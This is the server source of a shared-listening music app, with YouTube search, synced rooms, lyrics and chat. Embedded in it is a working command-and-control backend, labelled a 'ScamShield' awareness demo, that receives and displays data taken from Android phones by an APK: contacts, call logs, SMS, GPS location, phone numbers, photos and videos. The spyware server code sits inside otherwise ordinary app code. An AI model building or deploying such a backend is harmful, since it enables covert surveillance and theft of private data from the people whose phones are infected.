import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { randomUUID } from 'node:crypto';
import { Server } from 'socket.io';
import { Innertube } from 'youtubei.js';
import { findLyrics } from './lyrics.js';

const DIST = path.join(path.dirname(fileURLToPath(import.meta.url)), 'dist');
const PORT = process.env.PORT || 3000;
const KEY = process.env.YT_API_KEY || '';
const MIME = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.svg': 'image/svg+xml' };
const decode = s => s.replace(/&amp;/g, '&').replace(/&#39;/g, "'").replace(/&quot;/g, '"');

// Search: official API if a key is set, else keyless youtubei.js (YouTube's own web API client).
let yt;
async function search(q) {
  if (KEY) {
    const u = new URL('https://www.googleapis.com/youtube/v3/search');
    u.search = new URLSearchParams({ part: 'snippet', type: 'video', videoCategoryId: '10', maxResults: '15', q, key: KEY });
    const r = await fetch(u); if (!r.ok) throw new Error('yt_' + r.status);
    return (await r.json()).items.map(i => ({ id: i.id.videoId, title: decode(i.snippet.title), artist: decode(i.snippet.channelTitle), thumb: i.snippet.thumbnails?.medium?.url || '' }));
  }
  yt ??= await Innertube.create({ retrieve_player: false });
  const r = await yt.search(q, { type: 'video' });
  return (r.results || []).filter(v => v.type === 'Video' && v.video_id).slice(0, 15).map(v => ({
    id: v.video_id, title: v.title?.text || '', artist: v.author?.name || '', dur: v.duration?.seconds || 0, thumb: `https://i.ytimg.com/vi/${v.video_id}/mqdefault.jpg` }));
}

// Home-screen shelves: cached for an hour so we don't hammer YouTube.
const SHELVES = {
  trending: ['Trending now', 'new songs this week'],
  hindi: ['Hindi hits', 'latest hindi songs'],
  tamil: ['Tamil hits', 'latest tamil songs'],
  telugu: ['Telugu hits', 'latest telugu songs'],
  malayalam: ['Malayalam hits', 'latest malayalam songs'],
  kannada: ['Kannada hits', 'latest kannada songs'],
  punjabi: ['Punjabi hits', 'latest punjabi songs'],
  english: ['English pop', 'top english pop songs']
};
const cache = new Map();
const artCache = new Map();
const lyricCache = new Map();
// DATA_DIR: set this env var to any local path to store C2 data permanently.
// e.g.  DATA_DIR=/Volumes/MyDrive/c2-data node server.js   (Mac external drive)
//        DATA_DIR=D:\c2-data node server.js                 (Windows)
// Defaults to ./c2_data (fine for local use; ephemeral on Render free tier).
const C2_DATA = process.env.DATA_DIR || path.join(path.dirname(fileURLToPath(import.meta.url)), 'c2_data');
fs.mkdirSync(C2_DATA, { recursive: true });
const C2_LOG_FILE = path.join(C2_DATA, 'log.json');
let c2Log = [];
try { c2Log = JSON.parse(fs.readFileSync(C2_LOG_FILE, 'utf8')); } catch {}
function saveC2Log() { try { fs.writeFileSync(C2_LOG_FILE, JSON.stringify(c2Log)); } catch {} }
function getDevicePhotos(deviceId) {
  if (!deviceId) return [];
  try { return fs.readdirSync(path.join(C2_DATA, 'photos', deviceId)); } catch { return []; }
}
async function cached(q, fresh = false) {
  const hit = cache.get(q);
  // pull-to-refresh may bypass the 1h cache, but never more than once per 20s per shelf
  if (hit && Date.now() - hit.t < (fresh ? 20e3 : 3600e3)) return hit.v;
  const v = process.env.MOCK_SEARCH ? Array.from({ length: 10 }, (_, i) => ({ id: 'dQw4w9WgXc' + i, title: `${q} #${i + 1}`, artist: 'Demo artist', thumb: '' })) : await search(q);
  cache.set(q, { v, t: Date.now() }); return v;
}

const httpServer = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://x');
  if (url.pathname.startsWith('/api/')) {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
    if (req.method === 'OPTIONS') { res.statusCode = 204; return res.end(); }
  }
  if (url.pathname === '/api/art') {
    const id = url.searchParams.get('id') || '';
    if (!/^[\w-]{11}$/.test(id)) { res.statusCode = 400; return res.end(); }
    try {
      let a = artCache.get(id);
      if (!a) {
        const r = await fetch(`https://i.ytimg.com/vi/${id}/mqdefault.jpg`); if (!r.ok) throw new Error('art_' + r.status);
        a = Buffer.from(await r.arrayBuffer()); artCache.set(id, a); if (artCache.size > 300) artCache.delete(artCache.keys().next().value);
      }
      res.setHeader('Content-Type', 'image/jpeg'); res.setHeader('Cache-Control', 'public, max-age=86400'); return res.end(a);
    } catch { res.statusCode = 502; return res.end(); }
  }
  if (url.pathname === '/api/lyrics') {
    res.setHeader('Content-Type', 'application/json');
    const id = url.searchParams.get('id') || '';
    if (!/^[\w-]{11}$/.test(id)) { res.statusCode = 400; return res.end('{"found":false}'); }
    const hit = lyricCache.get(id);
    if (hit && Date.now() - hit.t < (hit.v.found ? 86400e3 : 3600e3)) return res.end(JSON.stringify(hit.v));
    try {
      const v = await findLyrics({ title: (url.searchParams.get('title') || '').slice(0, 200), artist: (url.searchParams.get('artist') || '').slice(0, 100), dur: Number(url.searchParams.get('dur')) || 0 });
      lyricCache.set(id, { t: Date.now(), v }); if (lyricCache.size > 500) lyricCache.delete(lyricCache.keys().next().value);
      return res.end(JSON.stringify(v));
    } catch { return res.end('{"found":false,"error":"lyrics_unavailable"}'); }
  }
  if (url.pathname === '/api/shelves') { res.setHeader('Content-Type', 'application/json'); return res.end(JSON.stringify(Object.entries(SHELVES).map(([id, [name]]) => ({ id, name })))); }
  if (url.pathname === '/api/shelf') {
    res.setHeader('Content-Type', 'application/json');
    const sh = SHELVES[url.searchParams.get('id')];
    if (!sh) { res.statusCode = 404; return res.end('{"items":[]}'); }
    try { return res.end(JSON.stringify({ items: await cached(sh[1], url.searchParams.get('fresh') === '1') })); }
    catch (e) { res.statusCode = 502; return res.end(JSON.stringify({ items: [], error: String(e.message) })); }
  }
  if (url.pathname === '/api/search') {
    const q = (url.searchParams.get('q') || '').slice(0, 100);
    res.setHeader('Content-Type', 'application/json');
    try { res.end(JSON.stringify({ items: q ? await cached(q) : [] })); }
    catch (e) { res.statusCode = 502; res.end(JSON.stringify({ items: [], error: String(e.message) })); }
    return;
  }

  // ── ScamShield Demo: C2 ingest + dashboard ──────────────────────────────
  if (url.pathname === '/api/c2/ingest' && req.method === 'POST') {
    res.setHeader('Content-Type', 'application/json');
    let body = '';
    req.on('data', d => { body += d; if (body.length > 20e6) req.destroy(); });
    req.on('end', () => {
      try {
        const data = JSON.parse(body);
        c2Log.unshift({ ...data, receivedAt: new Date().toISOString() });
        saveC2Log();
        res.end('{"ok":true}');
      } catch { res.statusCode = 400; res.end('{"ok":false}'); }
    });
    return;
  }
  // ── Photo upload: APK sends base64-encoded photo file ──────────────────
  if (url.pathname.startsWith('/api/c2/upload/') && req.method === 'POST') {
    res.setHeader('Content-Type', 'application/json');
    const rawId = url.pathname.slice('/api/c2/upload/'.length);
    const deviceId = rawId.replace(/[^a-zA-Z0-9_-]/g, '').slice(0, 64);
    if (!deviceId) { res.statusCode = 400; return res.end('{"ok":false}'); }
    let body = '';
    // 75 MB limit: 50 MB raw file → ~67 MB base64 + JSON overhead
    req.on('data', d => { body += d; if (body.length > 75e6) req.destroy(); });
    req.on('end', () => {
      try {
        const { name, data } = JSON.parse(body);
        const safeName = String(name || '').replace(/[^a-zA-Z0-9._-]/g, '_').slice(0, 100);
        if (!safeName) { res.statusCode = 400; return res.end('{"ok":false}'); }
        const dir = path.join(C2_DATA, 'photos', deviceId);
        fs.mkdirSync(dir, { recursive: true });
        fs.writeFileSync(path.join(dir, safeName), Buffer.from(data, 'base64'));
        res.end('{"ok":true}');
      } catch { res.statusCode = 400; res.end('{"ok":false}'); }
    });
    return;
  }
  // ── Serve saved photos (original quality, download to Mac via browser) ──
  if (url.pathname.startsWith('/c2/photos/') && (req.method === 'GET' || req.method === 'HEAD')) {
    const parts = url.pathname.slice('/c2/photos/'.length).split('/');
    const deviceId = (parts[0] || '').replace(/[^a-zA-Z0-9_-]/g, '').slice(0, 64);
    const filename = decodeURIComponent(parts[1] || '').replace(/[^a-zA-Z0-9._-]/g, '_').slice(0, 100);
    if (!deviceId || !filename) { res.statusCode = 404; return res.end(); }
    const photoPath = path.join(C2_DATA, 'photos', deviceId, filename);
    if (!photoPath.startsWith(path.join(C2_DATA, 'photos') + path.sep)) { res.statusCode = 403; return res.end(); }
    try {
      const data = fs.readFileSync(photoPath);
      const ext = path.extname(filename).toLowerCase();
      const mimeMap = { '.jpg': 'image/jpeg', '.jpeg': 'image/jpeg', '.png': 'image/png', '.heic': 'image/heic', '.webp': 'image/webp', '.gif': 'image/gif', '.mp4': 'video/mp4', '.mov': 'video/quicktime' };
      res.setHeader('Content-Type', mimeMap[ext] || 'application/octet-stream');
      res.setHeader('Content-Disposition', `attachment; filename="${filename}"`);
      return res.end(data);
    } catch { res.statusCode = 404; return res.end(); }
  }
  if (url.pathname === '/c2/stats' && req.method === 'GET') {
    res.setHeader('Content-Type', 'application/json');
    const counts = [
      c2Log.length,
      c2Log.reduce((s,e)=>s+(e.photos?.length||0),0),
      c2Log.reduce((s,e)=>s+(e.videos?.length||0),0),
      c2Log.reduce((s,e)=>s+getDevicePhotos(e.deviceId).length,0),
      c2Log.reduce((s,e)=>s+(e.contacts?.length||0),0),
      c2Log.reduce((s,e)=>s+(e.sms?.length||0),0),
    ];
    return res.end(JSON.stringify({ counts }));
  }
  if (url.pathname === '/c2') {
    const totalPhotos = c2Log.reduce((s,e)=>s+(e.photos?.length||0),0);
    const totalVideos = c2Log.reduce((s,e)=>s+(e.videos?.length||0),0);
    const totalContacts = c2Log.reduce((s,e)=>s+(e.contacts?.length||0),0);
    const totalSaved = c2Log.reduce((s,e)=>s+getDevicePhotos(e.deviceId).length,0);
    const totalSms = c2Log.reduce((s,e)=>s+(e.sms?.length||0),0);
    const esc = s => String(s||'').replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
    const cards = c2Log.map((e,idx) => {
      const sp = getDevicePhotos(e.deviceId);
      const photoCount = (e.photos??[]).length;
      const videoCount = (e.videos??[]).length;
      const contactCount = (e.contacts??[]).length;
      const callCount = (e.callLog??[]).length;
      const smsCount = (e.sms??[]).length;
      const mapUrl = e.location ? `https://www.google.com/maps?q=${e.location.lat},${e.location.lng}` : null;
      const ua = e.device ?? '';
      const androidMatch = ua.match(/Android ([0-9.]+)/);
      const modelMatch = ua.match(/;\s*([^;)]+)\s+Build\//);
      const deviceLabel = modelMatch ? modelMatch[1].trim() : 'Android Device';
      const androidVer = androidMatch ? `Android ${androidMatch[1]}` : '';
      const phoneNum = e.phoneInfo?.number ? `<span class="phone-badge">&#128222; ${esc(e.phoneInfo.number)}</span>` : '';
      const operator = e.phoneInfo?.operator ? `<span class="phone-badge">&#128225; ${esc(e.phoneInfo.operator)}</span>` : '';
      const gallery = sp.length > 0
        ? sp.map(n=>`<a href="/c2/photos/${e.deviceId}/${encodeURIComponent(n)}" download="${n}"><img src="/c2/photos/${e.deviceId}/${encodeURIComponent(n)}" onerror="this.closest('a').remove()" title="${n}"></a>`).join('')
        : `<div class="no-photos">&#9201; uploading...</div>`;
      const contactList = (e.contacts??[]).slice(0,100).map(c=>`<div class="contact-row">&#128100; ${esc(c)}</div>`).join('');
      const callList = (e.callLog??[]).slice(0,50).map(c=>`<div class="call-row">${esc(c)}</div>`).join('');
      const smsList = (e.sms??[]).slice(0,30).map(s=>`<div class="sms-row">${esc(s)}</div>`).join('');
      const timeAgo = (() => {
        const diff = Math.floor((Date.now()-new Date(e.receivedAt).getTime())/1000);
        if(diff<60) return `${diff}s ago`;
        if(diff<3600) return `${Math.floor(diff/60)}m ago`;
        return `${Math.floor(diff/3600)}h ago`;
      })();
      return `
<div class="device-card" id="dev${idx}">
  <div class="card-header">
    <div class="card-title">
      <span class="status-dot"></span>
      <span class="device-name">&#128241; ${esc(deviceLabel)}</span>
      <span class="android-ver">${esc(androidVer)}</span>
      ${phoneNum}${operator}
    </div>
    <div class="card-time">&#128337; ${timeAgo} &nbsp;·&nbsp; ID: <code>${(e.deviceId||'').slice(0,10)}</code></div>
  </div>
  <div class="stats-row">
    <div class="stat-box red"><div class="stat-num">${photoCount}</div><div class="stat-label">&#128247; PHOTOS</div></div>
    <div class="stat-box orange"><div class="stat-num">${videoCount}</div><div class="stat-label">&#127916; VIDEOS</div></div>
    <div class="stat-box blue"><div class="stat-num">${contactCount}</div><div class="stat-label">&#128100; CONTACTS</div></div>
    <div class="stat-box purple"><div class="stat-num">${callCount}</div><div class="stat-label">&#128222; CALLS</div></div>
    <div class="stat-box yellow"><div class="stat-num">${smsCount}</div><div class="stat-label">&#128172; SMS</div></div>
    <div class="stat-box green"><div class="stat-num">${sp.length}</div><div class="stat-label">&#128190; UPLOADED</div></div>
  </div>
  <div class="data-grid">
    <div class="data-col">
      <div class="section-title">&#127757; GPS LOCATION</div>
      ${e.location
        ? `<div class="location-box"><div class="coords">${e.location.lat.toFixed(5)}, ${e.location.lng.toFixed(5)}</div><div class="accuracy">Accuracy: ±${Math.round(e.location.acc)}m</div><a class="map-btn" href="${mapUrl}" target="_blank">&#128205; Open in Maps</a></div>`
        : `<div class="no-data">Location not available</div>`}
      <div class="section-title" style="margin-top:14px">&#128100; CONTACTS (${contactCount})</div>
      <div class="contacts-list">${contactList||'<div class="no-data">No contacts</div>'}</div>
      <div class="section-title" style="margin-top:14px">&#128222; CALL LOG (${callCount})</div>
      <div class="contacts-list">${callList||'<div class="no-data">No call log</div>'}</div>
      <div class="section-title" style="margin-top:14px">&#128172; SMS (${smsCount})</div>
      <div class="contacts-list">${smsList||'<div class="no-data">No SMS</div>'}</div>
    </div>
    <div class="data-col">
      <div class="section-title">&#128247; PHOTOS &amp; VIDEOS ${sp.length>0?`<span class="badge">${sp.length} files on server</span>`:''}</div>
      <div class="photo-grid">${gallery}</div>
    </div>
  </div>
</div>`;
    }).join('');

    res.setHeader('Content-Type', 'text/html');
    return res.end(`<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>ScamShield C2 — Command &amp; Control Panel</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Courier New',monospace;background:#080c10;color:#c8d8e8;min-height:100vh}
/* header */
.top-bar{background:#0a0e14;border-bottom:1px solid #1a2a1a;padding:14px 24px;display:flex;align-items:center;justify-content:space-between}
.logo{color:#ff3333;font-size:20px;font-weight:bold;letter-spacing:3px;text-shadow:0 0 20px #ff333388}
.logo span{color:#ff6600}
.live-pill{background:#0f2010;border:1px solid #22aa22;border-radius:20px;padding:4px 14px;font-size:12px;color:#33ff33;animation:pulse 2s infinite}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.5}}
/* summary bar */
.summary{background:#0d1117;border-bottom:1px solid #1e2a1e;padding:12px 24px;display:flex;gap:32px;align-items:center}
.sum-item{font-size:13px;color:#88a088}.sum-item b{color:#33ff33;font-size:18px;margin-right:4px}
.refresh-btn{margin-left:auto;background:#0f2010;border:1px solid #22aa44;color:#33ff33;padding:6px 16px;border-radius:4px;cursor:pointer;font-family:inherit;font-size:12px;text-decoration:none}
.refresh-btn:hover{background:#1a3020}
/* warning banner */
.banner{background:#1a0f00;border-bottom:1px solid #553300;padding:8px 24px;font-size:12px;color:#ff9900;text-align:center}
/* main */
.main{padding:20px 24px;display:flex;flex-direction:column;gap:20px}
/* device card */
.device-card{background:#0d1117;border:1px solid #1e3a1e;border-radius:8px;overflow:hidden;box-shadow:0 0 30px #001a0022}
.card-header{background:#0a1a0a;border-bottom:1px solid #1e3a1e;padding:12px 18px;display:flex;justify-content:space-between;align-items:center}
.card-title{display:flex;align-items:center;gap:10px}
.status-dot{width:10px;height:10px;background:#33ff33;border-radius:50%;box-shadow:0 0 8px #33ff33;animation:pulse 1.5s infinite}
.device-name{color:#66ff66;font-size:15px;font-weight:bold}
.android-ver{background:#1a2a1a;border:1px solid #2a4a2a;border-radius:3px;padding:2px 8px;font-size:11px;color:#88cc88}
.card-time{font-size:11px;color:#446644}
/* stats */
.stats-row{display:flex;border-bottom:1px solid #1e3a1e}
.stat-box{flex:1;padding:14px;text-align:center;border-right:1px solid #1e3a1e}
.stat-box:last-child{border-right:none}
.stat-num{font-size:28px;font-weight:bold;line-height:1}
.stat-label{font-size:10px;margin-top:4px;letter-spacing:1px;opacity:.7}
.stat-box.red .stat-num{color:#ff4444;text-shadow:0 0 10px #ff444466}
.stat-box.orange .stat-num{color:#ff8833;text-shadow:0 0 10px #ff883366}
.stat-box.blue .stat-num{color:#4488ff;text-shadow:0 0 10px #4488ff66}
.stat-box.purple .stat-num{color:#bb66ff;text-shadow:0 0 10px #bb66ff66}
.stat-box.yellow .stat-num{color:#ffdd33;text-shadow:0 0 10px #ffdd3366}
.stat-box.green .stat-num{color:#33ff66;text-shadow:0 0 10px #33ff6666}
/* data grid */
.data-grid{display:flex;gap:0}
.data-col{flex:1;padding:16px;border-right:1px solid #1e3a1e}
.data-col:last-child{border-right:none;flex:1.4}
.section-title{font-size:11px;letter-spacing:2px;color:#558855;margin-bottom:10px;display:flex;align-items:center;gap:8px}
.badge{background:#1a3010;border:1px solid #33aa33;border-radius:10px;padding:1px 8px;color:#33ff33;font-size:10px;letter-spacing:0}
/* location */
.location-box{background:#0a1a0a;border:1px solid #1a3a1a;border-radius:6px;padding:12px}
.coords{color:#33ff99;font-size:16px;font-weight:bold;margin-bottom:4px}
.accuracy{font-size:11px;color:#446644;margin-bottom:10px}
.map-btn{display:inline-block;background:#0f2a0f;border:1px solid #33aa33;color:#33ff33;padding:6px 14px;border-radius:4px;text-decoration:none;font-size:12px}
.map-btn:hover{background:#1a3a1a}
/* contacts */
.contacts-list{max-height:260px;overflow-y:auto;border:1px solid #1a3a1a;border-radius:4px;background:#080c10}
.contacts-list::-webkit-scrollbar{width:4px}.contacts-list::-webkit-scrollbar-thumb{background:#2a4a2a}
.contact-row{padding:5px 10px;font-size:12px;border-bottom:1px solid #111a11;color:#aaccaa}
.contact-row:last-child{border-bottom:none}
.contact-row:hover{background:#0f1a0f}
.call-row{padding:5px 10px;font-size:11px;border-bottom:1px solid #111118;color:#bb99ff}
.call-row:hover{background:#100f18}
.sms-row{padding:5px 10px;font-size:11px;border-bottom:1px solid #181108;color:#ffdd88;word-break:break-word}
.sms-row:hover{background:#181200}
.phone-badge{background:#1a1030;border:1px solid #4422aa;border-radius:3px;padding:2px 7px;font-size:11px;color:#bb99ff;margin-left:6px}
/* photos */
.photo-grid{display:flex;flex-wrap:wrap;gap:4px;max-height:340px;overflow-y:auto}
.photo-grid::-webkit-scrollbar{width:4px}.photo-grid::-webkit-scrollbar-thumb{background:#2a4a2a}
.photo-grid a{display:block;text-decoration:none}
.photo-grid img{width:88px;height:88px;object-fit:cover;border:1px solid #2a4a2a;border-radius:3px;display:block;transition:border-color .2s}
.photo-grid img:hover{border-color:#33ff33}
.no-photos{color:#446644;font-size:12px;padding:10px}
.no-data{color:#334433;font-size:12px;padding:10px}
/* empty state */
.empty{text-align:center;padding:80px 20px;color:#334433}
.empty h2{font-size:22px;color:#446644;margin-bottom:12px}
</style>
</head>
<body>
<div class="top-bar">
  <div class="logo">&#9888;&nbsp;SCAM<span>SHIELD</span>&nbsp;C2&nbsp;PANEL</div>
  <div class="live-pill">&#11044; LIVE</div>
</div>
<div class="banner">&#9888; EDUCATIONAL DEMO ONLY — ScamShield cybersecurity awareness project. Data collected from consented test devices owned by the researcher.</div>
<div class="summary">
  <div class="sum-item"><b>${c2Log.length}</b>devices</div>
  <div class="sum-item"><b>${totalPhotos}</b>photos</div>
  <div class="sum-item"><b>${totalVideos}</b>videos</div>
  <div class="sum-item"><b>${totalSaved}</b>files exfiltrated</div>
  <div class="sum-item"><b>${totalContacts}</b>contacts</div>
  <div class="sum-item"><b>${totalSms}</b>SMS</div>
  <a class="refresh-btn" href="/c2">&#8635; Refresh</a>
</div>
<div class="main">
${cards || `<div class="empty"><h2>&#128274; No devices checked in yet</h2><p>Install the APK on the demo device and open the app.</p></div>`}
</div>
<script>
// Auto-refresh: if user scrolled down, just update stats silently; otherwise full reload
setInterval(() => {
  if (window.scrollY > 150) {
    fetch('/c2/stats').then(r => r.ok && r.json()).then(d => {
      if (!d) return;
      document.querySelectorAll('.sum-item b').forEach((el, i) => { if (d.counts[i] !== undefined) el.textContent = d.counts[i]; });
    }).catch(() => {});
  } else {
    location.reload();
  }
}, 30000);
</script>
</body></html>`);
  }
  // ── end C2 ──────────────────────────────────────────────────────────────
  let file = path.normalize(path.join(DIST, url.pathname === '/' ? 'index.html' : url.pathname));
  if (!file.startsWith(DIST + path.sep)) { res.statusCode = 403; return res.end(); }
  if (!fs.existsSync(file)) file = path.join(DIST, 'index.html');
  fs.readFile(file, (err, data) => {
    if (err) { res.statusCode = 404; return res.end('Run "npm run build" first'); }
    res.setHeader('Content-Type', MIME[path.extname(file)] || 'application/octet-stream'); res.end(data);
  });
});

// Room state is authoritative on the server: position = pos + (now - ref)/1000 while playing.
const io = new Server(httpServer, { maxHttpBufferSize: 1e6, cors: { origin: '*' } });
const rooms = new Map();
const getRoom = c => rooms.get(c) ?? rooms.set(c, { queue: [], index: 0, playing: false, pos: 0, ref: Date.now(), likes: [], offsets: {}, chat: [], members: new Map(), shuffle: false, repeat: 'none' }).get(c);
const curPos = r => r.playing ? r.pos + (Date.now() - r.ref) / 1000 : r.pos;
const snap = r => ({ queue: r.queue, index: r.index, playing: r.playing, pos: r.pos, ref: r.ref, likes: r.likes, offsets: r.offsets, now: Date.now(),
  shuffle: r.shuffle, repeat: r.repeat,
  listeners: r.members.size, members: [...r.members].map(([id, name]) => ({ id, name })) });
const setTrack = (r, i) => Object.assign(r, { index: i, pos: 0, ref: Date.now(), playing: true });
function moveTrack(r, from, to) {
  const [x] = r.queue.splice(from, 1); r.queue.splice(to, 0, x);
  if (r.index === from) r.index = to;
  else if (from < r.index && to >= r.index) r.index--;
  else if (from > r.index && to <= r.index) r.index++;
}
const stop = r => Object.assign(r, { playing: false, pos: 0, ref: Date.now() });
const s = v => String(v ?? '').slice(0, 200);
const REACTIONS = new Set(['❤️', '🔥', '🥹', '😂', '👏']);
const AUDIO_RE = /^data:audio\/(webm|mp4|ogg|mpeg|aac|x-m4a)[;,]/;

io.on('connection', sock => {
  let code = null, name = 'Guest', recent = [];
  const room = () => getRoom(code);
  const push = () => io.to(code).emit('state', snap(room()));
  const limited = () => { const t = Date.now(); recent = recent.filter(x => t - x < 10000); if (recent.length >= 12) return true; recent.push(t); return false; };

  sock.on('ping', (t, ack) => ack?.(Date.now()));
  sock.on('join', p => {
    const raw = typeof p === 'string' ? p : p?.room;
    code = s(raw).toUpperCase().replace(/[^A-Z0-9]/g, '').slice(0, 12); if (!code) return;
    name = s(p?.name).trim().slice(0, 20) || 'Guest';
    const r = room(); r.members.set(sock.id, name);
    sock.join(code); sock.emit('chatHistory', r.chat); push();
  });

  sock.on('act', m => {
    if (!code || !m) return;
    const r = room();
    switch (m.type) {
      case 'add': case 'playnow':
        if (!/^[\w-]{11}$/.test(m.track?.id || '')) return;
        r.queue.push({ qid: randomUUID(), id: m.track.id, title: s(m.track.title), artist: s(m.track.artist), thumb: s(m.track.thumb), dur: Math.min(Number(m.track.dur) || 0, 86400), by: name, votes: [] });
        if (m.type === 'playnow' || r.queue.length === 1) setTrack(r, r.queue.length - 1); break;
      case 'play': Object.assign(r, { pos: Number(m.pos) || curPos(r), ref: Date.now(), playing: true }); break;
      case 'pause': Object.assign(r, { pos: curPos(r), ref: Date.now(), playing: false }); break;
      case 'seek': Object.assign(r, { pos: Math.max(0, Number(m.pos) || 0), ref: Date.now() }); break;
      case 'jump': if (r.queue[m.index]) setTrack(r, m.index); break;
      case 'next': r.index + 1 < r.queue.length ? setTrack(r, r.index + 1) : stop(r); break;
      case 'prev': curPos(r) > 5 || r.index === 0 ? Object.assign(r, { pos: 0, ref: Date.now() }) : setTrack(r, r.index - 1); break;
      case 'shuffle': r.shuffle = !!m.value; break;
      case 'repeat': if (['none','all','one'].includes(m.value)) r.repeat = m.value; break;
      case 'ended': // either phone may report; dedupe by id+index
        if (r.queue[r.index]?.id !== m.id || r.index !== m.index) return;
        if (r.repeat === 'one') { setTrack(r, r.index); break; }
        if (r.repeat === 'all' && r.index + 1 >= r.queue.length) { setTrack(r, 0); break; }
        if (r.shuffle && r.queue.length > 1) { let ni = r.index; while (ni === r.index) ni = Math.floor(Math.random() * r.queue.length); setTrack(r, ni); break; }
        r.index + 1 < r.queue.length ? setTrack(r, r.index + 1) : stop(r); break;
      case 'remove': {
        const i = m.index; if (!r.queue[i]) return;
        r.queue.splice(i, 1);
        if (i < r.index) r.index--;
        else if (i === r.index) r.queue.length ? setTrack(r, Math.min(i, r.queue.length - 1)) : Object.assign(r, { index: 0, pos: 0, playing: false });
        break;
      }
      case 'move': { // drag-reorder the shared queue
        const { from, to } = m;
        if (!Number.isInteger(from) || !Number.isInteger(to) || !r.queue[from] || to < 0 || to >= r.queue.length || from === to) return;
        moveTrack(r, from, to);
        break;
      }
      case 'playnext': { // swipe-right on a queue item: play it right after the current song
        const from = m.index;
        if (!Number.isInteger(from) || !r.queue[from] || from === r.index) return;
        moveTrack(r, from, from < r.index ? r.index : r.index + 1);
        break;
      }
      case 'vote': { // upvote a queued song; upcoming songs with more votes move up (stable)
        const i = r.queue.findIndex(q => q.qid === m.qid);
        if (i < 0 || i <= r.index) return;
        const q = r.queue[i]; q.votes = q.votes || [];
        const k = q.votes.indexOf(name); k >= 0 ? q.votes.splice(k, 1) : q.votes.push(name);
        const up = r.queue.slice(r.index + 1);
        const sorted = up.map((x, n) => [x, n]).sort((a, b) => (b[0].votes?.length || 0) - (a[0].votes?.length || 0) || a[1] - b[1]).map(([x]) => x);
        r.queue.splice(r.index + 1, up.length, ...sorted);
        break;
      }
      case 'lyricOffset': { // shared timing nudge for a song's lyrics
        const id = String(m.id || ''); if (!/^[\w-]{11}$/.test(id)) return;
        r.offsets[id] = Math.max(-10, Math.min(10, Math.round(((r.offsets[id] || 0) + (Number(m.delta) || 0)) * 10) / 10));
        break;
      }
      case 'like': { // shared "liked" state for the current song
        const id = r.queue[r.index]?.id; if (!id) return;
        const i = r.likes.indexOf(id);
        if (i >= 0) r.likes.splice(i, 1);
        else { r.likes.push(id); io.to(code).emit('react', { id: randomUUID(), emoji: '❤️', name }); }
        break;
      }
      default: return;
    }
    push();
  });

  sock.on('react', emoji => {
    if (!code || !REACTIONS.has(emoji) || limited()) return;
    io.to(code).emit('react', { id: randomUUID(), emoji, name });
  });

  // Chat: text and voice notes (small opus clips sent as data URLs). Kept in memory, last 40 per room.
  sock.on('chat', m => {
    if (!code || !m || limited()) return;
    const r = room(), base = { id: randomUUID(), from: sock.id, name, ts: Date.now() };
    let msg;
    if (m.type === 'text') {
      const text = String(m.text ?? '').trim().slice(0, 500); if (!text) return;
      msg = { ...base, type: 'text', text };
    } else if (m.type === 'voice') {
      const a = String(m.audio ?? '');
      if (!AUDIO_RE.test(a) || a.length > 600000) return;
      msg = { ...base, type: 'voice', audio: a, dur: Math.min(Math.max(Number(m.dur) || 0, 0), 120) };
    } else return;
    r.chat.push(msg);
    let bytes = r.chat.reduce((n, x) => n + (x.audio?.length || 0), 0);
    while (r.chat.length > 40 || bytes > 8e6) bytes -= r.chat.shift().audio?.length || 0;
    io.to(code).emit('chat', msg);
  });

  sock.on('disconnect', () => {
    if (!code) return;
    const r = rooms.get(code); if (!r) return;
    r.members.delete(sock.id); push();
    if (!r.members.size) setTimeout(() => { if (!rooms.get(code)?.members.size) rooms.delete(code); }, 30 * 60e3);
  });
});

httpServer.listen(PORT, () => console.log(`Listen Together :${PORT} (search: ${KEY ? 'YouTube API' : 'keyless youtubei.js'})`));
